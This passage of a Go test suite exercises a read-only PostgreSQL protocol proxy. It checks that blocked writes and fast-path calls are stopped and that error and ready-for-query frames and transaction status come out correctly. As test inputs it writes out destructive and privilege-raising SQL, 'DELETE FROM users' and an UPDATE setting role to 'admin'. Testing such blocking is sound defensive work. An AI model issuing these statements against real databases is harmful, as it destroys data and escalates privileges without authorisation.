				_ = c1.SetReadDeadline(time.Time{})
				t.Fatalf("read failed after %q: %v", string(got), rerr)
			}
			got = append(got, mt)
			if mt == 'Z' {
				break
			}
		}
		_ = c1.SetReadDeadline(time.Time{})
		<-writeDone

		if string(got) != "EZ" {
			t.Fatalf("expected exact client frames EZ, got %q", string(got))
		}
		assertSentinelQueryOK(t, c1)

		_ = writePGFrame(c1, 'X', nil)
		<-done

		st.mu.Lock()
		defer st.mu.Unlock()
		if len(st.upstreamQs) != 1 || st.upstreamQs[0] != "SELECT 42" {
			t.Fatalf("blocked Q during ignore_till_sync must not reach upstream; got upstreamQs=%v", st.upstreamQs)
		}
	})

	// Subtest 1b (pipelined race): P("s1", "SELECT * FROM nonexistent") + H + blocked Q + S pipelined
	// while upstream error is still in flight -> drainOpenBatchForSimpleQuery observes sawErr=true and discards Q.
	t.Run("upstream_ignore_till_sync_pipelined_blocked_Q", func(t *testing.T) {
		c1, st, done := startSession(t, false, 25*time.Millisecond)

		writeDone := make(chan struct{})
		go func() {
			defer close(writeDone)
			_ = writePGFrame(c1, 'P', []byte("s1\x00SELECT * FROM nonexistent\x00\x00\x00"))
			_ = writePGFrame(c1, 'H', nil)
			_ = writePGFrame(c1, 'Q', []byte("DELETE FROM users\x00"))
			_ = writePGFrame(c1, 'S', nil)
		}()

		var got []byte
		_ = c1.SetReadDeadline(time.Now().Add(3 * time.Second))
		for {
			mt, _, rerr := readBackendOrFrontendFrame(c1)
			if rerr != nil {
				_ = c1.SetReadDeadline(time.Time{})
				t.Fatalf("read failed after %q: %v", string(got), rerr)
			}
			got = append(got, mt)
			if mt == 'Z' {
				break
			}
		}
		_ = c1.SetReadDeadline(time.Time{})
		<-writeDone

		if string(got) != "EZ" {
			t.Fatalf("expected exact client frames EZ for pipelined ignore_till_sync, got %q", string(got))
		}
		assertSentinelQueryOK(t, c1)

		_ = writePGFrame(c1, 'X', nil)
		<-done

		st.mu.Lock()
		defer st.mu.Unlock()
		if len(st.upstreamQs) != 1 || st.upstreamQs[0] != "SELECT 42" {
			t.Fatalf("pipelined blocked Q during ignore_till_sync must not reach upstream; got upstreamQs=%v", st.upstreamQs)
		}
	})

	// Subtest 2: Blocked P("s1", "DELETE FROM users") + allowed Q("SELECT 1") + S
	// -> assert Q is NOT forwarded to upstream and client receives exact EZ.
	t.Run("virtual_ignore_till_sync_blocked_P_discards_allowed_Q", func(t *testing.T) {
		c1, st, done := startSession(t, false, 0)

		writeDone := make(chan struct{})
		go func() {
			defer close(writeDone)
			_ = writePGFrame(c1, 'P', []byte("s1\x00DELETE FROM users\x00\x00\x00"))
			_ = writePGFrame(c1, 'Q', []byte("SELECT 1\x00"))
			_ = writePGFrame(c1, 'S', nil)
		}()

		var got []byte
		_ = c1.SetReadDeadline(time.Now().Add(2 * time.Second))
		for {
			mt, _, rerr := readBackendOrFrontendFrame(c1)
			if rerr != nil {
				_ = c1.SetReadDeadline(time.Time{})
				t.Fatalf("read failed after %q: %v", string(got), rerr)
			}
			got = append(got, mt)
			if mt == 'Z' {
				break
			}
		}
		_ = c1.SetReadDeadline(time.Time{})
		<-writeDone

		if string(got) != "EZ" {
			t.Fatalf("expected exact client frames EZ, got %q", string(got))
		}
		assertSentinelQueryOK(t, c1)

		_ = writePGFrame(c1, 'X', nil)
		<-done

		st.mu.Lock()
		defer st.mu.Unlock()
		if len(st.upstreamQs) != 1 || st.upstreamQs[0] != "SELECT 42" {
			t.Fatalf("allowed Q after blocked P must NOT be forwarded to upstream; got upstreamQs=%v", st.upstreamQs)
		}
	})

	// Subtest 3: Blocked P("s1", "DELETE FROM users") + H (emits 'E') + allowed Q("SELECT 1")
	// and blocked Q("UPDATE ...") + S -> assert client receives exact EZ.
	t.Run("virtual_ignore_till_sync_blocked_P_flush_discards_subsequent_Qs", func(t *testing.T) {
		c1, st, done := startSession(t, false, 0)

		var got []byte
		writeFlushDone := make(chan struct{})
		go func() {
			defer close(writeFlushDone)
			_ = writePGFrame(c1, 'P', []byte("s1\x00DELETE FROM users\x00\x00\x00"))
			_ = writePGFrame(c1, 'H', nil)
		}()

		_ = c1.SetReadDeadline(time.Now().Add(2 * time.Second))
		mtE, plE, err := readBackendOrFrontendFrame(c1)
		_ = c1.SetReadDeadline(time.Time{})
		if err != nil || mtE != 'E' || !strings.Contains(parsePGErrorText(plE), "blocked") {
			t.Fatalf("expected synthetic blocked 'E' on Flush, got mt=%q err=%v", mtE, err)
		}
		<-writeFlushDone
		got = append(got, mtE)

		writeRestDone := make(chan struct{})
		go func() {
			defer close(writeRestDone)
			_ = writePGFrame(c1, 'Q', []byte("SELECT 1\x00"))
			_ = writePGFrame(c1, 'Q', []byte("UPDATE users SET role='admin'\x00"))
			_ = writePGFrame(c1, 'S', nil)
		}()

		_ = c1.SetReadDeadline(time.Now().Add(2 * time.Second))
		for {
			mt, _, rerr := readBackendOrFrontendFrame(c1)
			if rerr != nil {
				_ = c1.SetReadDeadline(time.Time{})
				t.Fatalf("read failed after %q: %v", string(got), rerr)
			}
			got = append(got, mt)
			if mt == 'Z' {
				break
			}
		}
		_ = c1.SetReadDeadline(time.Time{})
		<-writeRestDone

		if string(got) != "EZ" {
			t.Fatalf("expected exact client frames EZ, got %q", string(got))
		}
		assertSentinelQueryOK(t, c1)

		_ = writePGFrame(c1, 'X', nil)
		<-done

		st.mu.Lock()
		defer st.mu.Unlock()
		if len(st.upstreamQs) != 1 || st.upstreamQs[0] != "SELECT 42" {
			t.Fatalf("subsequent Qs after blocked P+H must NOT be forwarded to upstream; got upstreamQs=%v", st.upstreamQs)
		}
	})

	// Subtest 4: P("s1", "SELECT * FROM nonexistent") + H + 'F' + S (with AutoKillCrit: false)
	// -> assert exact EZ (no spurious 'E'/'Z' from fast-path 'F').
	t.Run("upstream_ignore_till_sync_suppresses_fastpath_F", func(t *testing.T) {
		c1, st, done := startSession(t, false, 0)

		var got []byte
		_ = writePGFrame(c1, 'P', []byte("s1\x00SELECT * FROM nonexistent\x00\x00\x00"))
		_ = writePGFrame(c1, 'H', nil)
		_ = c1.SetReadDeadline(time.Now().Add(2 * time.Second))
		mtE, plE, err := readBackendOrFrontendFrame(c1)
		_ = c1.SetReadDeadline(time.Time{})
		if err != nil || mtE != 'E' || !strings.Contains(parsePGErrorText(plE), "nonexistent") {
			t.Fatalf("expected upstream nonexistent 'E', got mt=%q err=%v", mtE, err)
		}
		got = append(got, mtE)

		writeDone := make(chan struct{})
		go func() {
			defer close(writeDone)
			_ = writePGFrame(c1, 'F', []byte{0, 0, 0, 1, 0, 0, 0, 0, 0, 0})
			_ = writePGFrame(c1, 'S', nil)
		}()

		_ = c1.SetReadDeadline(time.Now().Add(2 * time.Second))
		for {
			mt, _, rerr := readBackendOrFrontendFrame(c1)
			if rerr != nil {
				_ = c1.SetReadDeadline(time.Time{})
				t.Fatalf("read failed after %q: %v", string(got), rerr)
			}
			got = append(got, mt)
			if mt == 'Z' {
				break
			}
		}
		_ = c1.SetReadDeadline(time.Time{})
		<-writeDone

		if string(got) != "EZ" {
			t.Fatalf("expected exact client frames EZ, got %q", string(got))
		}
		assertSentinelQueryOK(t, c1)

		_ = writePGFrame(c1, 'X', nil)
		<-done

		st.mu.Lock()
		defer st.mu.Unlock()
		if st.upstreamFs != 0 {
			t.Fatalf("upstream must NEVER receive fast-path 'F', got %d", st.upstreamFs)
		}
		if len(st.upstreamQs) != 1 || st.upstreamQs[0] != "SELECT 42" {
			t.Fatalf("unexpected upstreamQs=%v", st.upstreamQs)
		}
	})

	// Subtest 4b: Blocked P("s1", "DELETE FROM users") + 'F' + S (with AutoKillCrit: false)
	// -> virtual ignore_till_sync also suppresses spurious 'E'/'Z' from 'F', client receives exact EZ.
	t.Run("virtual_ignore_till_sync_suppresses_fastpath_F", func(t *testing.T) {
		c1, st, done := startSession(t, false, 0)

		writeDone := make(chan struct{})
		go func() {
			defer close(writeDone)
			_ = writePGFrame(c1, 'P', []byte("s1\x00DELETE FROM users\x00\x00\x00"))
			_ = writePGFrame(c1, 'F', []byte{0, 0, 0, 1, 0, 0, 0, 0, 0, 0})
			_ = writePGFrame(c1, 'S', nil)
		}()

		var got []byte
		_ = c1.SetReadDeadline(time.Now().Add(2 * time.Second))
		for {
			mt, _, rerr := readBackendOrFrontendFrame(c1)
			if rerr != nil {
				_ = c1.SetReadDeadline(time.Time{})
				t.Fatalf("read failed after %q: %v", string(got), rerr)
			}
			got = append(got, mt)
			if mt == 'Z' {
				break
			}
		}
		_ = c1.SetReadDeadline(time.Time{})
		<-writeDone

		if string(got) != "EZ" {
			t.Fatalf("expected exact client frames EZ, got %q", string(got))
		}
		assertSentinelQueryOK(t, c1)

		_ = writePGFrame(c1, 'X', nil)
		<-done

		st.mu.Lock()
		defer st.mu.Unlock()
		if st.upstreamFs != 0 {
			t.Fatalf("upstream must NEVER receive fast-path 'F', got %d", st.upstreamFs)
		}
		if len(st.upstreamQs) != 1 || st.upstreamQs[0] != "SELECT 42" {
			t.Fatalf("unexpected upstreamQs=%v", st.upstreamQs)
		}
	})
}

func TestLoop6BlockedSimpleQueryAndFastPathSyncTxStatus(t *testing.T) {
	type serverStats struct {
		mu         sync.Mutex
		syncCount  int
		upstreamQs []string
		upstreamFs int
	}

	startSession := func(t *testing.T, autoKillCrit bool) (client net.Conn, stats *serverStats, done <-chan struct{}) {
		t.Helper()
		c1, c2 := net.Pipe()
		u1, u2 := net.Pipe()
		t.Cleanup(func() {
			_ = c1.Close()
			_ = u2.Close()
		})

		st := &serverStats{}
		go func() {
			defer u2.Close()
			_, _ = readClientStartup(u2)
			var auth0 [4]byte
			_ = writePGFrame(u2, 'R', auth0[:])
			_ = sendReadyForQuery(u2, 'I')
			// Handle post-auth enforcement Simple Query
			if mt, _, err := readBackendOrFrontendFrame(u2); err == nil && mt == 'Q' {
				_ = writePGFrame(u2, 'C', []byte("SET\x00"))
				_ = sendReadyForQuery(u2, 'I')
			}

			type frame struct {
				mt byte
				pl []byte
			}
			var pending []frame
			var txStatus byte = 'I'
			var lastParsedSQL string
			var boundSQL string

			for {
				mt, pl, err := readBackendOrFrontendFrame(u2)
				if err != nil || mt == 'X' {
					return
				}
				switch mt {
				case 'F':
					st.mu.Lock()
					st.upstreamFs++
					st.mu.Unlock()
				case 'Q':
					rawSQL := strings.TrimSuffix(string(pl), "\x00")
					st.mu.Lock()
					st.upstreamQs = append(st.upstreamQs, rawSQL)
					st.mu.Unlock()
					for _, f := range pending {
						_ = writePGFrame(u2, f.mt, f.pl)
					}
					pending = nil
					upper := strings.ToUpper(strings.TrimSpace(rawSQL))
					switch {
					case strings.HasPrefix(upper, "BEGIN"):
						txStatus = 'T'
						_ = writePGFrame(u2, 'C', []byte("BEGIN\x00"))
					case strings.HasPrefix(upper, "COMMIT"):
						txStatus = 'I'
						_ = writePGFrame(u2, 'C', []byte("COMMIT\x00"))
					default:
						_ = writePGFrame(u2, 'C', []byte(rawSQL+"\x00"))
					}
					_ = sendReadyForQuery(u2, txStatus)
				case 'P':
					lastParsedSQL = strings.ToUpper(strings.TrimSpace(extractParseSQL(pl)))
					pending = append(pending, frame{'1', nil})
				case 'B':
					boundSQL = lastParsedSQL
					pending = append(pending, frame{'2', nil})
				case 'E':
					switch {
					case strings.HasPrefix(boundSQL, "BEGIN"):
						txStatus = 'T'
						pending = append(pending, frame{'C', []byte("BEGIN\x00")})
					case strings.HasPrefix(boundSQL, "COMMIT"):
						txStatus = 'I'
						pending = append(pending, frame{'C', []byte("COMMIT\x00")})
					default:
						pending = append(pending, frame{'C', []byte("SELECT 1\x00")})
					}
				case 'C':
					pending = append(pending, frame{'3', nil})
				case 'H':
					for _, f := range pending {
						_ = writePGFrame(u2, f.mt, f.pl)
					}
					pending = nil
				case 'S':
					st.mu.Lock()
					st.syncCount++
					st.mu.Unlock()
					for _, f := range pending {
						_ = writePGFrame(u2, f.mt, f.pl)
					}
					pending = nil
					_ = sendReadyForQuery(u2, txStatus)
				}
			}
		}()

		doneCh := make(chan struct{})
		go func() {
			_, _ = ServeSession(c2, u1, Options{
				Username:     "u",
				Password:     []byte("pw"),
				ReadOnly:     true,
				AutoKillCrit: autoKillCrit,
			})
			close(doneCh)
		}()

		var sb bytes.Buffer
		var ver [4]byte
		binary.BigEndian.PutUint32(ver[:], protoVer30)
		sb.Write(ver[:])
		sb.WriteString("user\x00u\x00\x00")
		var sl [4]byte
		binary.BigEndian.PutUint32(sl[:], uint32(sb.Len()+4))
		_, _ = c1.Write(sl[:])
		_, _ = c1.Write(sb.Bytes())
		for {
			mt, pl, err := readBackendOrFrontendFrame(c1)
			if err != nil {
				t.Fatalf("startup failed: %v", err)
			}
			if mt == 'Z' {
				if len(pl) != 1 || pl[0] != 'I' {
					t.Fatalf("expected startup Z('I'), got %q", pl)
				}
				break
			}
		}
		return c1, st, doneCh
	}

	// Subtest 1: Startup Z('I') -> Extended P("","BEGIN") + B + E (no S) -> blocked Q("DELETE FROM users")
	// -> assert client receives 1, 2, C, E, Z where Z byte is strictly 'T' (NOT stale 'I') AND upstream received 'S'.
	t.Run("blocked_Q_after_open_extended_BEGIN_syncs_tx_status_T", func(t *testing.T) {
		c1, st, done := startSession(t, false)

		writeDone := make(chan struct{})
		go func() {
			defer close(writeDone)
			_ = writePGFrame(c1, 'P', []byte("\x00BEGIN\x00\x00\x00"))
			_ = writePGFrame(c1, 'B', []byte("\x00\x00\x00\x00\x00\x00\x00\x00"))
			_ = writePGFrame(c1, 'E', []byte("\x00\x00\x00\x00\x00"))
			_ = writePGFrame(c1, 'Q', []byte("DELETE FROM users\x00"))
		}()

		var got []byte
		var zStatus byte
		var errText string
		_ = c1.SetReadDeadline(time.Now().Add(3 * time.Second))
		for {
			mt, pl, err := readBackendOrFrontendFrame(c1)
			if err != nil {
				_ = c1.SetReadDeadline(time.Time{})
				t.Fatalf("read failed after %q: %v", string(got), err)
			}
			got = append(got, mt)
			if mt == 'E' {
				errText = parsePGErrorText(pl)
			}
			if mt == 'Z' {
				if len(pl) == 1 {
					zStatus = pl[0]
				}
				break
			}
		}
		_ = c1.SetReadDeadline(time.Time{})
		<-writeDone

		if string(got) != "12CEZ" {
			t.Fatalf("expected exact wire frames 12CEZ, got %q", string(got))
		}
		if !strings.Contains(errText, "blocked") {
			t.Fatalf("expected blocked ErrorResponse, got %q", errText)
		}
		if zStatus != 'T' {
			t.Fatalf("expected ReadyForQuery tx status 'T' after extended BEGIN + blocked Q, got %q (stale lastTxStatus)", zStatus)
		}

		_ = writePGFrame(c1, 'X', nil)
		<-done

		st.mu.Lock()
		defer st.mu.Unlock()
		if st.syncCount != 1 {
			t.Fatalf("expected mock upstream to receive exactly 1 Sync ('S'), got %d", st.syncCount)
		}
		if len(st.upstreamQs) != 0 {
			t.Fatalf("blocked Q must not reach upstream; got upstreamQs=%v", st.upstreamQs)
		}
	})

	// Subtest 2: Startup Z('I') -> Q("BEGIN") (Z('T')) -> Extended P("","COMMIT") + B + E (no S)
	// -> fast-path 'F' (with AutoKillCrit: false) -> assert client receives 1, 2, C, E, Z where
	// Z byte is strictly 'I' (NOT stale 'T') AND upstream received 'S'.
	t.Run("fastpath_F_after_open_extended_COMMIT_syncs_tx_status_I", func(t *testing.T) {
		c1, st, done := startSession(t, false)

		_ = writePGFrame(c1, 'Q', []byte("BEGIN\x00"))
		_ = c1.SetReadDeadline(time.Now().Add(2 * time.Second))
		mtC, _, err := readBackendOrFrontendFrame(c1)
		if err != nil || mtC != 'C' {
			_ = c1.SetReadDeadline(time.Time{})
			t.Fatalf("expected CommandComplete for Q(BEGIN), got mt=%q err=%v", mtC, err)
		}
		mtZ, plZ, err := readBackendOrFrontendFrame(c1)
		_ = c1.SetReadDeadline(time.Time{})
		if err != nil || mtZ != 'Z' || len(plZ) != 1 || plZ[0] != 'T' {
			t.Fatalf("expected ReadyForQuery Z('T') after Q(BEGIN), got mt=%q pl=%q err=%v", mtZ, plZ, err)
		}

		writeDone := make(chan struct{})
		go func() {
			defer close(writeDone)
			_ = writePGFrame(c1, 'P', []byte("\x00COMMIT\x00\x00\x00"))
			_ = writePGFrame(c1, 'B', []byte("\x00\x00\x00\x00\x00\x00\x00\x00"))
			_ = writePGFrame(c1, 'E', []byte("\x00\x00\x00\x00\x00"))
			_ = writePGFrame(c1, 'F', []byte{0, 0, 0, 1, 0, 0, 0, 0, 0, 0})
		}()

		var got []byte
		var zStatus byte
		var errText string
		_ = c1.SetReadDeadline(time.Now().Add(3 * time.Second))
		for {
			mt, pl, err := readBackendOrFrontendFrame(c1)
			if err != nil {
				_ = c1.SetReadDeadline(time.Time{})
				t.Fatalf("read failed after %q: %v", string(got), err)
			}
			got = append(got, mt)
			if mt == 'E' {
				errText = parsePGErrorText(pl)
			}
			if mt == 'Z' {
				if len(pl) == 1 {
					zStatus = pl[0]
				}
				break
			}
		}
		_ = c1.SetReadDeadline(time.Time{})
		<-writeDone

		if string(got) != "12CEZ" {
			t.Fatalf("expected exact wire frames 12CEZ, got %q", string(got))
		}
		if !strings.Contains(errText, "FunctionCall") {
			t.Fatalf("expected blocked FunctionCall ErrorResponse, got %q", errText)
		}
		if zStatus != 'I' {
			t.Fatalf("expected ReadyForQuery tx status 'I' after extended COMMIT + fast-path F, got %q (stale lastTxStatus)", zStatus)
		}

		_ = writePGFrame(c1, 'X', nil)
		<-done

		st.mu.Lock()
		defer st.mu.Unlock()
		if st.syncCount != 1 {
			t.Fatalf("expected mock upstream to receive exactly 1 Sync ('S'), got %d", st.syncCount)
		}
		if st.upstreamFs != 0 {
			t.Fatalf("upstream must NEVER receive fast-path 'F', got %d", st.upstreamFs)
		}
		if len(st.upstreamQs) != 1 || st.upstreamQs[0] != "BEGIN" {
			t.Fatalf("expected only BEGIN in upstreamQs, got %v", st.upstreamQs)
		}
	})
}
